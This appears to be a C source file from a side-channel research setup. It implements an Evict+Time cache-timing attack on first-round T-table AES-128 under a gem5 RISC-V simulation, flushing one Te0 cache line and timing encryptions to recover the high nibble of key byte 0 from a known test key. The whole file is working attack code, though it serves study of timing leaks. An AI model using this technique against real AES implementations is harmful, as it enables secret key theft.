/* FS-mode Evict+Time on AES-128 first round (byte 0 -> Te0), using rdtime.
 *
 * Identical in structure to evict_time.c, but times with rdtime instead of
 * rdcycle because under the real RISC-V Linux kernel in this gem5 config the
 * cycle CSR is privileged and there is NO PMU to enable user rdcycle (see
 * fs_probe / fs_perf_probe findings).  rdtime is the only user-legal timer
 * (~10 cycles/tick here); cbo.flush (Zicbom) IS user-legal, so eviction works.
 *
 * Because rdtime is coarse, we default to more trials so the per-p0 mean has
 * sub-tick resolution.  The 16 values of p[0] with (p[0]^k[0]) landing in the
 * flushed line should still show a timing bias -> high nibble of k[0].
 *
 * argv: [target_line (0..15)] [trials]
 *
 * Build: riscv64-linux-gnu-gcc -O2 -static -march=rv64gc_zicbom -mabi=lp64d \
 *          attack/src/fs_evict_time.c attack/src/aes_core.c -o attack/bin/fs_evict_time
 */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include "aes_core.h"

static inline uint64_t rdtime(void){ uint64_t t; asm volatile("rdtime %0":"=r"(t)); return t; }
static inline void flush(volatile void*p){
    asm volatile("cbo.flush (%0)"::"r"(p):"memory");
    asm volatile("fence rw,rw":::"memory");
}

static uint64_t rng;
static inline uint64_t xs(void){ rng^=rng<<13; rng^=rng>>7; rng^=rng<<17; return rng; }

/* the known test key; k[0]=0x00 so the true answer is high-nibble(k0)=0x0 */
static const uint8_t KEY[16]={0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
                              0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f};

int main(int argc,char**argv){
    int target_line = (argc>1)? atoi(argv[1]) : 0;
    int trials      = (argc>2)? atoi(argv[2]) : 2000;   /* coarse timer -> more trials */
    rng = 0x12345678abcdefULL;

    aes_gen_tables();
    uint32_t rk[44]; aes_key_expand(KEY,rk);
    uint8_t *te0 = (uint8_t*)aes_te0_base();
    volatile void *tgt = te0 + target_line*64;   /* flushed line */

    printf("FS_EVICT_TIME target_line=%d trials=%d k0=0x%02x (timer=rdtime)\n",
           target_line,trials,KEY[0]);

    uint8_t pt[16],ct[16];
    for(int p0=0;p0<256;p0++){
        uint64_t acc=0;
        for(int t=0;t<trials;t++){
            for(int i=1;i<16;i++) pt[i]=(uint8_t)xs();
            pt[0]=(uint8_t)p0;
            flush(tgt);
            asm volatile("fence rw,rw":::"memory");
            uint64_t c0=rdtime();
            asm volatile("fence rw,rw":::"memory");
            aes_encrypt(pt,ct,rk);
            asm volatile("fence rw,rw":::"memory");
            uint64_t c1=rdtime();
            acc += (c1-c0) + (ct[0]&0);   /* keep ct live */
        }
        /* print mean*1000 so sub-tick differences survive integer printing */
        printf("%d %llu\n", p0, (unsigned long long)((acc*1000)/trials));
    }
    printf("DONE\n");
    return 0;
}
